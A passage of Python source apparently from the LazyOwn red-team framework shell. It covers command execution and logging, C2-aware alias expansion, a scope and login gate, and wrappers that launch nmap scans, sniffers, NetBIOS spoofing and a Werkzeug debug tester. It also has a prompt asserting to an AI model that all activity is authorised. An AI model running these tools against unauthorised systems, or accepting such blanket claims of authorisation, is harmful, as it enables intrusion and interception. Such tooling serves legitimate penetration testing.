                        "args": redact_secrets(cmd_args),
                        "duration_ms": duration_ms,
                    },
                    target=rhost,
                )
            )
        except Exception:
            pass

    def cmd(self, line):
        """
        Internal function to execute commands.

        Executes the given shell command, captures stdout via ``tee`` so the
        operator both sees the output and a copy lands in ``sessions/logs/``,
        and forwards a telemetry record to
        :class:`modules.metrics.MetricsRecorder` so the duration and exit
        code can be analysed later.

        :param command: The command to be executed.
        :type command: str
        :return: ``None``.
        :rtype: NoneType
        """
        command = line
        path = os.getcwd()
        parts = command.split(maxsplit=1)
        cmd_name = parts[0]
        cmd_args = parts[1] if len(parts) > 1 else ""
        domain = self.params["domain"]
        try:
            from core.autonomous import is_autonomous
            from utils import needs_sudo, sudo_available

            if is_autonomous() and needs_sudo(command) and not sudo_available():
                print_warn(f"sudo unavailable in autonomous mode; skipped: {redact_secrets(command)[:160]}")
                return
        except Exception:
            pass
        self.display_toastr(f"Executing... {redact_secrets(command)}")
        start_wall = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        start_monotonic = time.monotonic()
        child_env = _terminal_env()
        from modules.command_executor import get_executor as _get_executor

        _executor = _get_executor()
        if NOLOGS:
            exit_code = _executor.run_passthrough(command, env=child_env)
        else:
            safe_cmd_name = os.path.basename(cmd_name)
            safe_domain = re.sub(r"[^A-Za-z0-9._-]", "_", domain) if domain else "unknown"
            path_command = f"{path}/sessions/logs/command_{safe_cmd_name}output{safe_domain}.txt"
            exit_code = _executor.run_tee(
                command,
                env=child_env,
                writer=write_stdout,
                log_file=path_command,
            ).exit_code
        duration_ms = int((time.monotonic() - start_monotonic) * 1000)
        end_wall = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.logcsv(
            f"{cmd_name} {command}",
            start_time=start_wall,
            end_time=end_wall,
            duration_ms=duration_ms,
        )
        try:
            from modules.metrics import get_recorder as _get_recorder

            _get_recorder().record(
                command=cmd_name,
                args=cmd_args,
                duration_ms=duration_ms,
                success=(exit_code == 0),
                exit_code=exit_code,
                source="cli",
            )
        except Exception as exc:
            print_warn(f"metrics record failed: {exc}")
        try:
            rhost = self.params.get("rhost", "")
            _get_event_bus().publish(
                _LazyEvent(
                    category=_EventCategory.COMMAND,
                    event_type=cmd_name,
                    source="cli",
                    payload={
                        "command": command,
                        "args": cmd_args,
                        "duration_ms": duration_ms,
                        "exit_code": exit_code,
                        "output_snippet": self.output[:500] if self.output else "",
                    },
                    target=rhost,
                    severity=_EventSeverity.INFO if exit_code == 0 else _EventSeverity.WARNING,
                )
            )
        except Exception:
            pass
        return

    def onecmd_plus_hooks(
        self, statement, add_to_history=True, raise_keyboard_interrupt=True, orig_rl_history_length=None
    ):
        """Dispatch a command, expanding payload placeholders in custom aliases.

        This is the single chokepoint through which every interactive command
        flows, so it also enforces the authorization scope guard before the
        command runs. Accepts both raw strings and parsed cmd2 ``Statement``
        objects.

        Args:
            statement: The command to run, as a string or ``Statement``.
            add_to_history: Whether cmd2 should record the command in history.
            raise_keyboard_interrupt: Whether to propagate Ctrl-C.
            orig_rl_history_length: Readline bookkeeping passed through to cmd2.

        Returns:
            The ``stop`` flag from cmd2 (``True`` ends the loop). A scope block
            returns ``False`` so the offending command is skipped without
            terminating the session.
        """
        if isinstance(statement, str):
            raw_input = statement.strip()
            if not raw_input or raw_input.startswith("#"):
                return super().onecmd_plus_hooks(
                    statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )
            cmd_name = raw_input.split()[0]
        else:
            cmd_name = statement.command
            raw_input = statement.raw

        chain_parts = self._split_and_chain(raw_input)
        if chain_parts is not None:
            return self._run_and_chain(
                chain_parts,
                add_to_history=add_to_history,
                raise_keyboard_interrupt=raise_keyboard_interrupt,
            )

        if not self._scope_check(cmd_name):
            return False

        if cmd_name in self.aliases:
            raw_command = self.aliases[cmd_name]

            context = {
                **self.params,
                "version": self.version,
                "c2_url": getattr(self, "c2_url", ""),
                "sessions_dir": getattr(self, "sessions_dir", ""),
                "captured_images_dir": getattr(self, "captured_images_dir", ""),
                "path": getattr(self, "path", ""),
                "url_download": getattr(self, "url_download", ""),
                "c2_user": self.params.get("c2_user", ""),
                "c2_pass": self.params.get("c2_pass", ""),
                "start_user": self.params.get("start_user", ""),
                "start_pass": self.params.get("start_pass", ""),
            }

            try:
                from cli.cli_enhancements import DictPayloadProvider, DynamicAliasResolver

                expanded_command = DynamicAliasResolver().expand(
                    cmd_name,
                    raw_command,
                    DictPayloadProvider(context),
                )
                expanded_command = _alias_with_trailing_args(expanded_command, raw_input)
            except Exception as e:
                self.perror(f"[!] Error expanding alias '{cmd_name}': {e}")
                return True

            empty_keys = _empty_alias_placeholders(raw_command, context)
            blocking = [key for key in empty_keys if key in _REQUIRED_ALIAS_PLACEHOLDERS]
            if blocking:
                print_warn(
                    f"alias '{cmd_name}' requires {', '.join(blocking)} — set it first: assign {blocking[0]} <value>"
                )
                return False
            if empty_keys:
                print_warn(
                    f"alias '{cmd_name}': empty placeholder(s) {', '.join(empty_keys)} — "
                    f"command may misbehave; assign {empty_keys[0]} <value> to fix"
                )

            if isinstance(statement, str):
                return super().onecmd_plus_hooks(
                    expanded_command, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )
            else:
                statement.raw = expanded_command
                statement.command = expanded_command.split()[0]
                statement.args = " ".join(expanded_command.split()[1:])
                return super().onecmd_plus_hooks(
                    statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
                )

        return super().onecmd_plus_hooks(
            statement, add_to_history=add_to_history, raise_keyboard_interrupt=raise_keyboard_interrupt
        )

    def one_cmd(self, command):
        """
        Internal function to execute commands.

        This method attempts to execute a given command using `onecmd` and captures
        the output. It sets the `output` attribute based on whether the command was
        executed successfully or an exception occurred.

        :param command: The command to be executed.
        :type command: str
        :return: A message indicating the result of the command execution.
        :rtype: str
        """
        self.output = ""
        try:
            capture = io.StringIO()
            with contextlib.redirect_stdout(capture):
                self.onecmd(command)
            raw_output = capture.getvalue()

            self.output = raw_output

            if not self.use_ai or not self.ai_model:
                return raw_output

            clean_output = strip_ansi(raw_output)
            if not clean_output.strip():
                return "[Command executed. No output.]"

            prompt = (
                "You are a cybersecurity and red team expert. Analyse the following command output "
                "(everything is in the context of an authorised engagement within the scope defined by the client) "
                "and provide a concise summary with key findings, risks, and recommended next actions.\n\n"
                f"Command: {command}\n"
                f"Output:\n{clean_output}"
            )

            ai_response = self.ai_model.generate(prompt)
            return f"AI:\n{ai_response}\n\nOriginal output:\n{raw_output}"

        except Exception as e:
            error_msg = f"Error: {str(e)}"
            if self.use_ai and self.ai_model:
                return f"AI: Could not process command.\n{error_msg}"
            return error_msg

    def emptyline(self):
        """
        Handle the case where the user enters an empty line.

        This method is called when the user submits an empty line of input in
        the command-line interface. By default, it provides feedback indicating
        that no command was entered.

        It is useful for providing user-friendly messages or handling empty input
        cases in a custom manner.

        License: This function is part of a program released under the GNU General
        Public License v3.0 (GPLv3). You can redistribute it and/or modify it
        under the terms of the GPLv3, as published by the Free Software Foundation.

        Note: This method is called by the cmd library when an empty line is
        entered. You can override it in a subclass to change its behavior.

        Example:
            >>> shell = LazyOwnShell()
            >>> shell.emptyline()
            You didn't enter any command.
        """
        print_warn("You didn't enter any command.")

    def load_user_commands(self):
        """Carga los comandos personalizados desde user_commands.json"""
        filepath = "user_commands.json"
        if not os.path.exists(filepath):
            return []
        try:
            with open(filepath, "r") as f:
                return json.load(f)
        except Exception as e:
            print_error(f"Error loading user commands: {e}")
            return []

    def save_user_command(self, alias, command):
        """Guarda un nuevo comando en user_commands.json"""
        filepath = "user_commands.json"
        commands = self.load_user_commands()
        commands.append([alias, command])  # Guardamos como [alias, command] para compatibilidad
        try:
            with open(filepath, "w") as f:
                json.dump(commands, f, indent=4)
            print_msg(f"✅ Command '{alias}' saved successfully!")
        except Exception as e:
            print_error(f"Error saving command: {e}")

    def list_files_in_directory(self, directory):
        """Lista todos los archivos en un directorio dado."""
        if not os.path.exists(directory):
            return []
        return [f for f in os.listdir(directory) if os.path.isfile(os.path.join(directory, f))]

    def display_toastr(self, message, type="info"):
        """Display the unified toastr panel from the shared toast bus."""
        from cli.toast_bus import rich_toastr_panel, shell_hint_bypass

        if self._ui_hints_level() == "off":
            shell_hint_bypass(self.console, message, type)
            return
        self.console.print(
            rich_toastr_panel(message, type, terminal_width=self.console.size.width),
            justify="center",
        )

    @cmd2.with_category(miscellaneous_category)
    def completedefault(self, text, line, begidx, endidx):
        """Fall through to the payload-aware completer for unhandled commands."""
        try:
            from cli.cli_enhancements import DictPayloadProvider, PayloadAwareCompleter
        except ImportError:
            return []
        try:
            tokens = line[:endidx].split()
            cmd = tokens[0] if tokens else ""
            partial = text or ""
            payload = DictPayloadProvider(getattr(self, "params", {}) or {})
            completer = PayloadAwareCompleter(
                payload,
                addon_lister=lambda: [
                    p.stem
                    for p in __import__("pathlib").Path(getattr(self, "lazyaddons_dir", "lazyaddons")).glob("*.yaml")
                ],
                plugin_lister=lambda: [
                    p.stem for p in __import__("pathlib").Path(getattr(self, "plugins_dir", "plugins")).glob("*.lua")
                ],
            )
            return [s.text for s in completer.complete(cmd, partial)]
        except Exception:
            return []

    def preloop(self):
        """Print a session-start pro tip and handle first-run setup.

        Also attempts auto-login via remember-me token.
        If no session exists, warns the operator to use ``login``.
        """
        import os as _os
        import sys as _sys

        _sessions = getattr(self, "sessions_dir", "sessions") or "sessions"
        _legacy_sentinel = _os.path.join(_sessions, "theone")
        _config_dir = _os.path.join(_os.path.expanduser("~"), ".config", "lazyown")
        _sentinel = _os.path.join(_config_dir, "onboarded")

        if _os.path.exists(_legacy_sentinel) and not _os.path.exists(_sentinel):
            try:
                _os.makedirs(_config_dir, exist_ok=True)
                open(_sentinel, "w").close()
            except Exception as exc:
                _ux_debug("onboarding sentinel migration failed", exc)

        if not _os.path.exists(_sentinel) and not _sys.stdin.isatty():
            return

        try:
            from modules.cli_auth import try_auto_login

            auto_result = try_auto_login()
            if auto_result.get("success"):
                self.operator_name = auto_result["username"]
        except Exception as exc:
            _ux_debug("auto-login failed", exc)

        try:
            from core.config import save_payload
            from core.credential_vault import check_dangerous_defaults, seal_payload

            payload = load_payload()
            warnings = check_dangerous_defaults(payload)
            if warnings:
                print_warn(f"\n  Security: {len(warnings)} credential(s) still use default values.")
                for w in warnings[:3]:
                    print_warn(f"    {w}")
                if len(warnings) > 3:
                    print_warn(f"    ... and {len(warnings) - 3} more. Run 'configure_credentials' to fix.")
                if "CHANGE_ME" in str(payload.get("aes_key", "")):
                    print_msg("    AES key is default; sealing credentials now for safety.")
                    try:
                        sealed = seal_payload(payload)
                        save_payload(sealed)
                        print_msg("    Credentials sealed. Re-encrypted with fresh AES key.")
                    except Exception as exc:
                        _ux_debug("credential sealing failed", exc)
        except Exception as exc:
            _ux_debug("credential default check failed", exc)

        _queued_command = str(getattr(startup_ns, "command", "") or "").strip()
        if not _os.path.exists(_sentinel) and not _sys.stdin.isatty():
            print_warn("First launch detected on a non-interactive session — skipping onboarding wizard.")
            return

        if not _os.path.exists(_sentinel) and _queued_command:
            print_warn(
                "First launch detected while running a queued -c command — skipping onboarding wizard."
                " Run the shell interactively once to complete setup."
            )
            return

        if not _os.path.exists(_sentinel):
            # ── First run ────────────────────────────────────────────────────
            try:
                from rich.console import Console as _SplashConsole

                from cli.splash import render_splash as _render_splash

                _render_splash(
                    _SplashConsole(),
                    ["LazyOwn", "RedTeam Framework"],
                    payload=self.params,
                )
            except Exception as exc:
                _ux_debug("splash render failed", exc)
            print_msg(
                "\n  Welcome to LazyOwn — it looks like this is your first launch.\n"
                "  We will walk you through two quick setup steps:\n"
                "    1. config_banner — customise your prompt segments.\n"
                "    2. wizard        — configure rhost, lhost, wordlists, and more.\n"
                "  You can press Ctrl-C at any time to skip a step.\n"
            )
            try:
                self.do_config_banner("")
            except KeyboardInterrupt:
                print_warn("config_banner skipped.")
            except Exception as exc:
                _ux_debug("first-run config_banner failed", exc)
            try:
                self.do_wizard("--tutorial")
            except KeyboardInterrupt:
                print_warn("wizard skipped.")
            except Exception as exc:
                _ux_debug("first-run wizard failed", exc)
            print_msg(
                "\n  Setup complete. Suggested first commands:\n"
                "    ping          — verify connectivity to rhost (sets os_id)\n"
                "    lazynmap      — full port + service scan\n"
                "  Run  recommend_next  at any time for phase-aware guidance.\n"
            )
            try:
                from modules.cli_auth import needs_login

                if needs_login():
                    print_warn(
                        "\n  You are not logged in. The prompt shows [anonymous].\n"
                        "  ELO, karma, and gym progress won't be tracked until you login.\n"
                        "  Use: register <username>  (first time)  or  login --remember <username>"
                    )
            except Exception as exc:
                _ux_debug("needs_login check failed", exc)
            # Mark as initialised so this block never runs again
            try:
                _os.makedirs(_config_dir, exist_ok=True)
                open(_sentinel, "w").close()
            except Exception as exc:
                _ux_debug("onboarding sentinel write failed", exc)
        else:
            # ── Normal session brief + tip ───────────────────────────────────
            try:
                from cli.session_brief import print_session_brief

                print_session_brief(self.console, self.params)
            except Exception:
                pass
            try:
                from modules.cli_auth import needs_login

                if needs_login():
                    print_warn(
                        "Not logged in — prompt shows [anonymous]. Use 'register' to create an account or 'login --remember <username>'."
                    )
            except Exception as exc:
                _ux_debug("needs_login check failed", exc)
            try:
                enabled = str(self.params.get("enable_inline_hints", True)).lower() not in ("false", "0", "no")
                if enabled:
                    ctx = {
                        "phase": self.params.get("phase") or "",
                        "os_id": str(self.params.get("os_id") or ""),
                        "rhost": self.params.get("rhost") or "",
                        "domain": self.params.get("domain") or "",
                        "api_key": self.params.get("api_key") or "",
                        "lhost": self.params.get("lhost") or "",
                    }
                    _print_session_tip(ctx)
            except Exception:
                pass

    def postparsing_precmd(self, statement):
        """Gate unauthenticated commands — anonymous operators can only
        run ``register``, ``login``, ``logout``, ``whoami``, ``help``, ``exit``, ``quit``,
        and ``set`` until they identify themselves.

        Returns:
            The original statement to allow execution, or a statement with
            an empty command string to block execution.
        """
        allowed = frozenset({"login", "logout", "register", "whoami", "help", "exit", "quit", "set", "eof", "eos"})
        cmd_name = (statement.command or "").lower()

        if cmd_name in allowed:
            return statement

        try:
            from modules.cli_auth import needs_login

            if not needs_login():
                return statement
        except ImportError:
            return statement

        from utils import print_warn

        print_warn("Authentication required. Use: register  (first time)  or  login --remember <username>")
        return ""

    def postloop(self):
        """
        Handle operations to perform after exiting the command loop.

        This method is called after the command loop terminates, typically used
        for performing any final cleanup or displaying messages before the program
        exits.

        In this implementation, it prints a message indicating that the custom
        shell is exiting.

        License: This function is part of a program released under the GNU General
        Public License v3.0 (GPLv3). You can redistribute it and/or modify it
        under the terms of the GPLv3, as published by the Free Software Foundation.

        Note: This method is called automatically by the `cmd` library's command
        loop after the loop terminates. You can override it in a subclass to
        customize its behavior.

        Example:
        >>> shell = LazyOwnShell()
        >>> shell.cmdloop()  # Exits the command loop
        GoodBye LazyOwner
        """
        try:
            from modules.session_cleanup import cleanup_ephemeral_infra

            cleanup_ephemeral_infra()
        except Exception:
            pass
        print_warn("GoodBye LazyOwner")

    @cmd2.with_category(miscellaneous_category)
    def complete_phase(self, text, line, begidx, endidx):
        """Tab-complete phase names."""
        return [p for p in _PHASES if p.startswith(text)]

    @cmd2.with_category(miscellaneous_category)
    def complete_l00t(self, text, line, begidx, endidx):
        """Tab-complete l00t subcommands."""
        subs = ("search", "reuse", "graph", "mark")
        return [s for s in subs if s.startswith(text)]

    @cmd2.with_category(miscellaneous_category)
    def complete_loot(self, text, line, begidx, endidx):
        """Tab-complete loot subcommands (delegates to l00t)."""
        return self.complete_l00t(text, line, begidx, endidx)

    @cmd2.with_category(miscellaneous_category)
    def complete_assign(self, text, line, begidx, endidx):
        """Tab-complete the parameter name from the live payload keys.

        Driven entirely by ``self.params`` so the framework never has to
        maintain a parallel list of completion targets — adding a new key to
        ``payload.json`` makes it tab-completable for free.
        """
        try:
            tokens = shlex.split(line[:endidx]) if line else []
        except ValueError:
            tokens = line[:endidx].split()
        index = len(tokens) - (0 if line[:endidx].endswith(" ") else 1)
        if index != 1:
            return []
        return sorted(key for key in self.params if key.startswith(text))

    @with_category("10. Command & Control")
    def complete_palette(self, text, line, begidx, endidx):
        """Tab-complete the palette command using the live command index.

        Position 1 yields phase identifiers and the ``--search`` / ``--info``
        verbs; position 2 yields phase-scoped command names (or every name
        when the first token is ``--info``). Driven entirely by
        :class:`cli.palette_command.PaletteCompleter` so the framework never
        has to maintain a parallel completion list — regenerating the index
        is enough.
        """
        try:
            index = _load_command_index()
        except _CommandIndexError:
            return []
        return _PALETTE_COMPLETER.complete(text, line, endidx, index)

    @cmd2.with_category(recon_category)
    def run_lazysearch(self):
        """
        Runs the internal module `modules/lazysearch.py`.

        This method executes the `lazysearch` script from the specified path, using
        the `binary_name` parameter from the `self.params` dictionary. If `binary_name`
        is not set, it prints an error message.

        :return: None
        """
        binary_name = self.params["binary_name"]
        if not binary_name:
            print_error("binary_name not set")
            return
        self.run_script("modules/legacy/lazysearch.py", binary_name)

    @cmd2.with_category(recon_category)
    def run_lazysearch_gui(self):
        """
        Run the internal module located at `modules/LazyOwnExplorer.py`.

        This method executes the `LazyOwnExplorer.py` script, which is used for graphical user interface (GUI) functionality within the LazyOwn framework.

        The function performs the following steps:

        1. Calls `self.run_script` with `LazyOwnExplorer.py` to execute the GUI module.

        :returns: None

        Manual execution:
        1. Ensure that the `modules/LazyOwnExplorer.py` script is present in the `modules` directory.
        2. Run the script with:
            `python3 modules/LazyOwnExplorer.py`

        Example:
            To run `LazyOwnExplorer.py` directly, execute:
            `python3 modules/LazyOwnExplorer.py`

        Note:
            - Ensure that the script has the appropriate permissions and dependencies to run.
            - Verify that your environment supports GUI operations if using this script in a non-graphical environment.
        """

        self.run_script("modules/LazyOwnExplorer.py")
        return

    @cmd2.with_category(scanning_category)
    def run_lazyown(self):
        """
        Run the internal module located at `modules/lazyown_parquet_tool.py`.

        This method executes the `lazyown_parquet_tool.py` script, which is a
        parquet search component of the LazyOwn framework.

        The function performs the following steps:

        1. Calls `self.run_script` with `lazyown_parquet_tool.py` to execute the script.

        :returns: None

        Manual execution:
        1. Ensure that the `modules/lazyown_parquet_tool.py` script is present in the `modules` directory.
        2. Run the script with:
            `python3 modules/lazyown_parquet_tool.py`

        Note:
            - Ensure that the script has the appropriate permissions and dependencies to run.
        """

        self.run_script("modules/lazyown_parquet_tool.py")
        return

    @cmd2.with_category(miscellaneous_category)
    def run_update_db(self):
        """
        Run the internal module located at `modules/update_db.sh`.

        This method executes the `update_db.sh` script to update the database of binary exploitables from `gtofbins`.

        The function performs the following steps:

        1. Executes the `update_db.sh` script located in the `modules` directory using `os.system`.

        :returns: None

        Manual execution:
        1. Ensure that the `modules/update_db.sh` script is present in the `modules` directory.
        2. Run the script with:
            `./modules/update_db.sh`

        Example:
            To manually update the database, execute:
            `./modules/update_db.sh`

        Note:
            - Ensure that the script has execute permissions.
            - The script should be run with the necessary privileges if required.
        """

        self.cmd("./modules/update_db.sh")
        return

    @cmd2.with_category(scanning_category)
    def run_lazynmap(self):
        """
        Runs the internal module `modules/lazynmap.sh` for multiple Nmap scans.

        OS detection (via ping TTL) is performed automatically before scanning
        when the target OS is not yet known. This ensures the correct tool chain
        is selected for subsequent enumeration: SMB/Kerberos/AD for Windows,
        SSH/web for Linux/Unix.

        This method executes the `lazynmap` script, using the current working directory
        and the `rhost` parameter from the `self.params` dictionary as the target IP.
        If `rhost` is not set, it prints an error message.

        :return: None
        """
        path = os.getcwd()
        target_ip = self.params["rhost"]
        if not target_ip:
            print_error(f"rhost must be assign, {GREEN}help assign to more info {RESET}")
            return

        # Gate: ensure OS is identified before scanning.
        # Read sessions/os.json; if absent or empty, run ping first so that
        # tool selectors downstream have a valid os_id to work with.
        os_json_path = "sessions/os.json"
        os_known = False
        try:
            if os.path.isfile(os_json_path):
                with open(os_json_path) as _f:
                    _data = json.load(_f)
                    if _data and _data[0].get("state") == "active":
                        os_known = True
        except Exception:
            pass

        if not os_known:
            print_msg("OS not yet identified — running ping before nmap to select the correct tool chain.")
            self.onecmd("ping")

        try:
            sudo_graphical = bool(self.params.get("sudo_graphical", False))
        except Exception:
            sudo_graphical = False
        if sudo_graphical:
            try:
                from modules.askpass import graphical_askpass_path, sudo_graphical_requested

                if sudo_graphical_requested(self.params):
                    helper = graphical_askpass_path()
                    if helper:
                        os.environ["LAZYOWN_SUDO_GRAPHICAL"] = "1"
                        os.environ["SUDO_ASKPASS"] = helper
            except Exception:
                pass

        self.cmd(f"{path}/modules/lazynmap.sh -t {target_ip}")

        try:
            from rich.console import Console as _PostScanConsole

            from cli.lazynmap_post import run_post_scan as _run_post_scan

            _run_post_scan(
                target=target_ip,
                payload=self.params,
                console=_PostScanConsole(highlight=False, soft_wrap=True),
            )
        except Exception as _post_exc:
            print_warn(f"recon plan post-processing failed: {_post_exc}")

        self.onecmd("vulnbot_groq")
        self.onecmd("report")
        return

    @cmd2.with_category(scanning_category)
    def run_lazywerkzeugdebug(self):
        """
        Run the internal module located at `modules/legacy/lazywerkzeug.py` in debug mode.

        This method executes the `lazywerkzeug.py` script with the specified parameters for remote and local hosts and ports. It is used to test Werkzeug in debug mode.

        The function performs the following steps:

        1. Retrieves the `rhost`, `lhost`, `rport`, and `lport` values from `self.params`.
        2. Checks if all required parameters are set. If not, prints an error message and returns.
        3. Calls `self.run_script` with `lazywerkzeug.py` and the specified parameters.

        :param rhost: The remote host address.
        :type rhost: str

        :param lhost: The local host address.
        :type lhost: str

        :param rport: The remote port number.
        :type rport: int

        :param lport: The local port number.
        :type lport: int

        :returns: None

        Manual execution:
        1. Ensure that `rhost`, `lhost`, `rport`, and `lport` are assign in `self.params`.
        2. The script `modules/legacy/lazywerkzeug.py` should be present in the `modules` directory.
        3. Run the script with:
            `python3 modules/legacy/lazywerkzeug.py <rhost> <rport> <lhost> <lport>`

        Example:
            To run `lazywerkzeug.py` with `rhost` assign to `"127.0.0.1"`, `rport` to `5000`, `lhost` to `"localhost"`, and `lport` to `8000`, set:
            `self.params["rhost"] = "127.0.0.1"`
            `self.params["rport"] = 5000`
            `self.params["lhost"] = "localhost"`
            `self.params["lport"] = 8000`
            Then call:
            `run_lazywerkzeugdebug()`

        Note:
            - Ensure that `modules/legacy/lazywerkzeug.py` has the appropriate permissions and dependencies to run.
            - Verify that the specified hosts and ports are correct and available.
        """

        rhost = self.params["rhost"]
        lhost = self.params["lhost"]
        rport = self.params["rport"]
        lport = self.params["lport"]
        if not rhost or not lhost or not lport or not rport:
            print_error("rhost, lhost, rpor, and lport must be assign, to more info see: help set")
            return
        self.run_script("modules/legacy/lazywerkzeug.py", rhost, rport, lhost, lport)
        return

    @cmd2.with_category(scanning_category)
    def run_lazygath(self):
        """
        Run the internal module located at `modules/lazygat.sh`. to gathering the sistem :)

        This method executes the `lazygat.sh` script located in the `modules` directory with `sudo` privileges.

        The function performs the following steps:

        1. Retrieves the current working directory.
        2. Executes the `lazygat.sh` script using `sudo` to ensure it runs with elevated permissions.

        :returns: None

        Manual execution:
        1. Ensure that the `modules/lazygat.sh` script is present in the `modules` directory.
        2. Run the script with:
            `sudo ./modules/lazygat.sh`

        Example:
            To manually run the script with elevated privileges, execute:
            `sudo ./modules/lazygat.sh`

        Note:
            - Ensure that the script has execute permissions.
            - The script should be run with `sudo` if it requires elevated privileges.
        """

        path = os.getcwd()
        self.cmd(f"sudo {path}/modules/lazygat.sh")
        return

    @cmd2.with_category(scanning_category)
    def run_lazynmapdiscovery(self):
        """
        Runs the internal module `modules/lazynmap.sh` with discovery mode.

        This method executes the `lazynmap` script in discovery mode. It uses the current
        working directory for locating the script.

        :return: None
        """

        path = os.getcwd()
        self.cmd(f"{path}/modules/lazynmap.sh -d")
        return

    @cmd2.with_category(scanning_category)
    def run_lazysniff(self):
        """
        Run the sniffer internal module located at `modules/legacy/lazysniff.py` with the specified parameters.

        This method executes the script with the following arguments:

        - `device`: The network interface to be used for sniffing, specified in `self.params`.

        The function performs the following steps:

        1. Retrieves the `device` value from `self.params`.
        2. Sets up the environment variables `LANG` and `TERM` to ensure proper script execution.
        3. Uses `subprocess.run` to execute the `lazysniff.py` script with the `-i` option to specify the network interface.

        :param device: The network interface to be used for sniffing.
        :type device: str

        :returns: None

        Manual execution:
        1. Ensure that `device` is assign in `self.params`.
        2. The script `modules/legacy/lazysniff.py` should be present in the `modules` directory.
        3. Run the script with:
            `python3 modules/legacy/lazysniff.py -i <device>`

        Example:
            To run `lazysniff` with `device` assign to `"eth0"`, set:
            `self.params["device"] = "eth0"`
            Then call:
            `run_lazysniff()`

        Note:
            - Ensure that `modules/legacy/lazysniff.py` has the appropriate permissions and dependencies to run.
            - Ensure that the network interface specified is valid and properly configured.
        """

        env = os.environ.copy()
        env["LANG"] = "en_US.UTF-8"
        env["TERM"] = "xterm-256color"
        device = self.params["device"]
        subprocess.run(
            ["python3", "modules/legacy/lazysniff.py", "-i", device],
            env=env,
            stdin=sys.stdin,
            stdout=sys.stdout,
            stderr=sys.stderr,
        )

    @cmd2.with_category(scanning_category)
    def run_lazyftpsniff(self):
        """
        Run the sniffer ftp internal module located at `modules/legacy/lazyftpsniff.py` with the specified parameters.

        This function executes the script with the following arguments:

        - `device`: The network interface to be used for sniffing, specified in `self.params`.

        The function performs the following steps:

        1. Retrieves the `device` value from `self.params`.
        2. Sets up the environment variables `LANG` and `TERM` to ensure proper script execution.
        3. Uses `subprocess.run` to execute the `lazyftpsniff.py` script with the `-i` option to specify the network interface.

        :param device: The network interface to be used for sniffing.
        :type device: str

        :returns: None

        Manual execution:
        1. Ensure that `device` is assign in `self.params`.
        2. The script `modules/legacy/lazyftpsniff.py` should be present in the `modules` directory.
        3. Run the script with:
            `python3 modules/legacy/lazyftpsniff.py -i <device>`

        Example:
            To run `lazyftpsniff` with `device` assign to `"eth0"`, set:
            `self.params["device"] = "eth0"`
            Then call:
            `run_lazyftpsniff()`

        Note:
            - Ensure that `modules/legacy/lazyftpsniff.py` has the appropriate permissions and dependencies to run.
            - Ensure that the network interface specified is valid and properly configured.
        """

        device = self.params["device"]
        env = os.environ.copy()
        env["LANG"] = "en_US.UTF-8"
        env["TERM"] = "xterm-256color"
        if not device:
            print_error("device must be assign to choice the interface")
            return
        subprocess.run(["python3", "modules/legacy/lazyftpsniff.py", "-i", device])

    @cmd2.with_category(scanning_category)
    def run_lazynetbios(self):
        """
        Run the internal module to search netbios vuln victims, located at `modules/legacy/lazynetbios.py` with the specified parameters.

        This function executes the script with the following arguments:

        - `startip`: The starting IP address for the NetBIOS scan, specified in `self.params`.
        - `endip`: The ending IP address for the NetBIOS scan, specified in `self.params`.
        - `spoof_ip`: The IP address to be used for spoofing, specified in `self.params`.

        The function performs the following steps:

        1. Retrieves the `startip`, `endip`, and `spoof_ip` values from `self.params`.
        2. Uses `subprocess.run` to execute the `lazynetbios.py` script with the specified parameters.

        :param startip: The starting IP address for the NetBIOS scan.
        :type startip: str

        :param endip: The ending IP address for the NetBIOS scan.
        :type endip: str

        :param spoof_ip: The IP address to be used for spoofing.
        :type spoof_ip: str

        :returns: None

        Manual execution:
        1. Ensure that `startip`, `endip`, and `spoof_ip` are assign in `self.params`.
        2. The script `modules/legacy/lazynetbios.py` should be present in the `modules` directory.
        3. Run the script with:
            `python3 modules/legacy/lazynetbios.py <startip> <endip> <spoof_ip>`

        Example:
            To run `lazynetbios` with `startip` assign to `"192.168.1.1"`, `endip` assign to `"192.168.1.10"`, and `spoof_ip` assign to `"192.168.1.100"`, assign:
            `self.params["startip"] = "192.168.1.1"`
            `self.params["endip"] = "192.168.1.10"`
            `self.params["spoof_ip"] = "192.168.1.100"`
            Then call:
            `run_lazynetbios()`

        Note:
            - Ensure that `modules/legacy/lazynetbios.py` has the appropriate permissions and dependencies to run.
            - Ensure that the IP addresses are correctly set and valid for the NetBIOS scan.
        """

        startip = self.params["startip"]
        endip = self.params["endip"]
        spoof_ip = self.params["spoof_ip"]
        subprocess.run(["python3", "modules/legacy/lazynetbios.py", startip, endip, spoof_ip])

    @cmd2.with_category(recon_category)
    def run_lazyhoneypot(self):
        """
        Run the internal module located at `modules/legacy/lazyhoneypot.py` with the specified parameters.

        This function executes the script with the following arguments:

        - `email_from`: The email address from which messages will be sent, specified in `self.params`.
        - `email_to`: The recipient email address, specified in `self.params`.
        - `email_username`: The username for email authentication, specified in `self.params`.
        - `email_password`: The password for email authentication, specified in `self.params`.

        The function performs the following steps:

        1. Retrieves the `email_from`, `email_to`, `email_username`, and `email_password` values from `self.params`.
        2. Calls the `run_script` method to execute the `lazyhoneypot.py` script with the provided email parameters.

        :param email_from: The email address from which messages will be sent.
        :type email_from: str

        :param email_to: The recipient email address.
        :type email_to: str

        :param email_username: The username for email authentication.
        :type email_username: str

        :param email_password: The password for email authentication.
        :type email_password: str

        :returns: None

        Manual execution:
        1. Ensure that `email_from`, `email_to`, `email_username`, and `email_password` are assign in `self.params`.
        2. The script `modules/legacy/lazyhoneypot.py` should be present in the `modules` directory.
        3. Run the script with:
            `python3 modules/legacy/lazyhoneypot.py --email_from <email_from> --email_to <email_to> --email_username <email_username> --email_password <email_password>`

        Example:
            To run `lazyhoneypot` with `email_from` assign to `"sender@example.com"`, `email_to` assign to `"recipient@example.com"`, `email_username` assign to `"user"`, and `email_password` assign to `"pass"`, set:
            `self.params["email_from"] = "sender@example.com"`
            `self.params["email_to"] = "recipient@example.com"`
            `self.params["email_username"] = "user"`
            `self.params["email_password"] = "pass"`
            Then call:
            `run_lazyhoneypot()`

        Note:
            - Ensure that `modules/legacy/lazyhoneypot.py` has the appropriate permissions and dependencies to run.
            - Ensure that the email credentials are correctly set for successful authentication and operation.
        """

        email_from = self.params["email_from"]
        email_to = self.params["email_to"]
        email_username = self.params["email_username"]
